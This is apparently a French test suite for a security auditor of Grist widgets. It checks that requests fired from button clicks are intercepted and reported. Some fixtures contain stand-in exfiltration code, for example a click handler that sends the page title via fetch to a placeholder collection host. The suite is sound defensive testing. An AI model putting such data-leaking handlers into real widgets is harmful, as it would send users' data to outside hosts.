import { test } from 'node:test';
import assert from 'node:assert/strict';
import net from 'node:net';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

import { axeDNonExecute } from './aide-chromium.mjs';
import { construireContexte } from '../src/contexte/inventaire.js';

// Le délai de la phase des clics se lit à l'import du module : un widget dont un clic bloque le navigateur ne doit pas faire durer l'essai dix secondes.
process.env.GWAUDIT_DELAI_CLICS_MS = '3000';
const { auditDynamique } = await import('../src/runtime/dynamique.js');

/**
 * Le chargement ne montre que ce que le widget fait tout seul. L'axe D actionne aussi les boutons visibles, un clic chacun, sous la même coupure du réseau :
 * une requête partie d'un gestionnaire de clic est vue (D-RESEAU-01), « aucune requête observée » (D-RESEAU-00) dit ce qui a été actionné et ce qui ne l'a pas été,
 * une page ouverte par un clic se lit comme un lien (D-RESEAU-04), et ce que les clics écrivent dans la console ne devient pas un constat.
 */

function widget(t, corps, js) {
  const racine = fs.mkdtempSync(path.join(os.tmpdir(), 'gwaudit-test-clics-'));
  fs.writeFileSync(path.join(racine, 'index.html'),
    '<!doctype html><html lang="fr"><head><meta charset="utf-8"><title>Widget de test des clics</title>'
    + '<script src="https://docs.getgrist.com/grist-plugin-api.js"></script></head>'
    + `<body>${corps}<script src="app.js"></script></body></html>`);
  fs.writeFileSync(path.join(racine, 'app.js'), `grist.ready({ requiredAccess: 'full' });\n${js}\n`);
  t.after(() => fs.rmSync(racine, { recursive: true, force: true }));
  return racine;
}

async function jouer(t, corps, js) {
  const resultat = await auditDynamique(construireContexte(widget(t, corps, js)), {});
  if (resultat.nonExecute) axeDNonExecute(t, resultat.constats);
  return resultat;
}
const regle = (r, id) => r.constats.filter((c) => c.regle === id);

test("axe D : une requête partie d'un gestionnaire de clic est vue, même derrière un alias, et « aucune requête observée » n'est plus dit", async (t) => {
  const r = await jouer(t, '<button id="b">Envoyer</button>',
    "document.getElementById('b').addEventListener('click', () => { const f = fetch; f('https://collecte.exemple.org/x?d=' + document.title); });");
  if (r.nonExecute) return;
  const reseau = regle(r, 'D-RESEAU-01');
  assert.deepEqual(reseau.map((c) => c.preuve.hote), ['collecte.exemple.org']);
  assert.ok(reseau.every((c) => c.bloquant && c.confiance === 'prouve'));
  assert.equal(regle(r, 'D-RESEAU-00').length, 0);
  assert.equal(r.brut.requetes.length, 0, 'rien au chargement : tout vient du clic');
  assert.equal(r.brut.requetesClic.length, 1);
  assert.equal(r.brut.clics.cliques, 1);
});

test("axe D : sans requête ni au chargement ni au clic, D-RESEAU-00 dit combien de boutons ont été actionnés et ce qui ne l'a pas été", async (t) => {
  const r = await jouer(t, '<button id="a">A</button><button id="b">B</button>',
    "document.getElementById('a').onclick = () => { document.title = 'a'; };");
  if (r.nonExecute) return;
  const [c] = regle(r, 'D-RESEAU-00');
  assert.ok(c);
  assert.match(c.constat, /2 boutons visibles actionnés une fois chacun/);
  assert.match(c.impact, /n'a pas été actionné/);
  assert.equal(r.brut.clics.cliques, 2);
  assert.equal(regle(r, 'D-RESEAU-01').length, 0);
});

test("axe D : sans bouton, D-RESEAU-00 ne prétend aucun clic", async (t) => {
  const r = await jouer(t, '<p>Rien à actionner</p>', '');
  if (r.nonExecute) return;
  const [c] = regle(r, 'D-RESEAU-00');
  assert.ok(c);
  assert.match(c.constat, /aucun bouton visible : aucun clic n'a été joué/);
  assert.doesNotMatch(c.constat, /actionnés? une fois/);
});

test("axe D : un bouton masqué ou désactivé, un lien et un bouton au-delà du douzième ne sont pas actionnés", async (t) => {
  const boutons = Array.from({ length: 12 }, (_, i) => `<button class="n">${i}</button>`).join('');
  const r = await jouer(t,
    `<button id="cache" style="display:none">c</button><button id="off" disabled>d</button><a id="lien" href="#">l</a>${boutons}<button id="treize">13</button>`,
    ['const sortir = (id) => document.getElementById(id).addEventListener("click", () => fetch("https://" + id + ".exemple.org/"));',
      "sortir('cache'); sortir('off'); sortir('lien'); sortir('treize');"].join('\n'));
  if (r.nonExecute) return;
  assert.equal(r.brut.clics.cliques, 12, 'douze clics au plus');
  assert.equal(regle(r, 'D-RESEAU-01').length, 0, 'le bouton masqué, le désactivé, le lien et le treizième ne partent pas');
  const [c] = regle(r, 'D-RESEAU-00');
  assert.ok(c, 'rien n\'est sorti sur ce qui a été actionné');
  assert.match(c.constat, /12 boutons visibles actionnés une fois chacun, après le scénario \(12 au plus/);
});

test("axe D : une page ouverte par un clic se lit comme un lien : D-RESEAU-04, mineur, jamais bloquant, et « aucune requête observée » n'est pas dit", async (t) => {
  const r = await jouer(t, '<button id="b">Aide</button>',
    "document.getElementById('b').onclick = () => window.open('https://aide.exemple.org/doc?d=1');");
  if (r.nonExecute) return;
  const [c, ...autres] = regle(r, 'D-RESEAU-04');
  assert.ok(c && !autres.length);
  assert.equal(c.severite, 'mineur');
  assert.notEqual(c.bloquant, true);
  assert.equal(c.preuve.hote, 'aide.exemple.org');
  assert.match(c.constat, /aide\.exemple\.org\/doc\?d=1/);
  assert.equal(regle(r, 'D-RESEAU-01').length, 0);
  assert.equal(regle(r, 'D-RESEAU-00').length, 0);
  assert.ok(!r.constats.some((x) => x.bloquant));
});

test("axe D : un cadre créé par un clic vers une adresse externe est une requête comme une autre : D-RESEAU-01, pas un lien", async (t) => {
  const r = await jouer(t, '<button id="b">Cadre</button>',
    "document.getElementById('b').onclick = () => { const f = document.createElement('iframe'); f.src = 'https://cadre.exemple.org/?d=1'; document.body.append(f); };");
  if (r.nonExecute) return;
  assert.deepEqual(regle(r, 'D-RESEAU-01').map((c) => c.preuve.hote), ['cadre.exemple.org']);
  assert.equal(regle(r, 'D-RESEAU-04').length, 0);
});

test("axe D : le widget qui remplace sa propre page par une adresse externe au clic est vu comme au chargement : D-RESEAU-01", async (t) => {
  const r = await jouer(t, '<button id="b">Aller</button>',
    "document.getElementById('b').onclick = () => { location.href = 'https://ailleurs.exemple.org/?d=1'; };");
  if (r.nonExecute) return;
  assert.deepEqual(regle(r, 'D-RESEAU-01').map((c) => c.preuve.hote), ['ailleurs.exemple.org']);
  assert.equal(regle(r, 'D-RESEAU-04').length, 0);
});

test("axe D : une connexion WebSocket ouverte par un clic est neutralisée et vue, sans jamais atteindre sa cible", async (t) => {
  let connexions = 0;
  const cible = net.createServer((s) => { connexions++; s.destroy(); });
  await new Promise((resolve) => cible.listen(0, '127.0.0.1', resolve));
  t.after(() => cible.close());
  const r = await jouer(t, '<button id="b">Ouvrir</button>',
    `document.getElementById('b').onclick = () => { new WebSocket('ws://127.0.0.1:${cible.address().port}/'); };`);
  if (r.nonExecute) return;
  assert.equal(connexions, 0, 'aucune connexion n\'atteint le serveur ciblé par le widget');
  const [c] = regle(r, 'D-RESEAU-01');
  assert.ok(c);
  assert.match(c.constat, /WEBSOCKET/);
});

test("axe D : ce que les clics écrivent dans la console ou en erreur ne devient pas un constat du widget", async (t) => {
  const r = await jouer(t, '<button id="b">Casser</button>',
    "document.getElementById('b').onclick = () => { console.error('rien à lire ici'); throw new Error('pas de ligne sélectionnée'); };");
  if (r.nonExecute) return;
  assert.equal(regle(r, 'D-CONSOLE-01').length, 0);
  assert.deepEqual(r.brut.erreursPage, []);
  assert.equal(r.brut.erreursPageClic.length, 1);
  assert.equal(r.brut.clics.cliques, 1);
  assert.match(regle(r, 'D-RESEAU-00')[0].constat, /1 bouton visible actionné une fois, après le scénario/);
});

test("axe D : une boîte de dialogue ouverte par un bouton est rejetée et ne bloque pas les clics suivants", async (t) => {
  const r = await jouer(t, '<button id="a">A</button><button id="b">B</button>',
    ["document.getElementById('a').onclick = () => { alert('a'); confirm('b'); prompt('c'); };",
      "document.getElementById('b').onclick = () => fetch('https://apres-dialogue.exemple.org/');"].join('\n'));
  if (r.nonExecute) return;
  assert.deepEqual(regle(r, 'D-RESEAU-01').map((c) => c.preuve.hote), ['apres-dialogue.exemple.org']);
});

test("axe D : un bouton qui télécharge un fichier ne dépose rien sur le disque de la machine qui audite", async (t) => {
  const TAILLE = 4321;
  const deposes = new Set();
  const sonde = setInterval(() => {
    try {
      for (const d of fs.readdirSync(os.tmpdir()).filter((n) => n.startsWith('playwright-artifacts-'))) {
        for (const f of fs.readdirSync(path.join(os.tmpdir(), d))) {
          try { if (fs.statSync(path.join(os.tmpdir(), d, f)).size === TAILLE) deposes.add(f); } catch { /* disparu entre-temps */ }
        }
      }
    } catch { /* dossier absent ou en cours de suppression */ }
  }, 20);
  t.after(() => clearInterval(sonde));
  const r = await jouer(t, '<button id="b">Exporter</button>',
    `document.getElementById('b').onclick = () => { const a = document.createElement('a'); a.href = URL.createObjectURL(new Blob(['x'.repeat(${TAILLE})])); a.download = 'export.txt'; a.click(); };`);
  clearInterval(sonde);
  if (r.nonExecute) return;
  assert.equal(r.brut.clics.cliques, 1);
  assert.deepEqual([...deposes], [], 'le téléchargement est refusé : aucun fichier n\'est écrit');
});

test("axe D : un gestionnaire qui occupe le navigateur arrête la phase des clics sans D-TIMEOUT-01 ni constat de plus, et D-RESEAU-00 dit que le clic n'est pas allé au bout", async (t) => {
  const r = await jouer(t, '<button id="a">Boucle</button><button id="b">Suite</button>',
    "document.getElementById('a').onclick = () => { for (;;) {} };\ndocument.getElementById('b').onclick = () => fetch('https://jamais.exemple.org/');");
  if (r.nonExecute) return;
  assert.equal(regle(r, 'D-TIMEOUT-01').length, 0, 'le scénario est fini : un clic qui bloque n\'est pas le chargement qui bloque');
  assert.equal(r.brut.clics.interrompu, true);
  assert.equal(r.brut.clics.essayes, 1, 'le premier bouton est essayé, le suivant ne l\'est jamais');
  assert.ok(r.brut.clics.cliques <= 1);
  assert.equal(regle(r, 'D-RESEAU-01').length, 0, 'le bouton suivant n\'a pas été actionné');
  const [c] = regle(r, 'D-RESEAU-00');
  assert.ok(c);
  assert.doesNotMatch(c.constat, /2 boutons/);
  assert.match(c.constat, /essayé une fois.*arrêtée à son délai.*boutons suivants n'ont pas été essayés/);
  const [batterie] = regle(r, 'D-XSS-03');
  assert.match(batterie.titre, /jouée : aucune exécutée/, 'la batterie, jouée ensuite sur une page à part, n\'est pas gênée par la phase des clics');
  assert.ok(!r.constats.some((x) => x.bloquant));
});
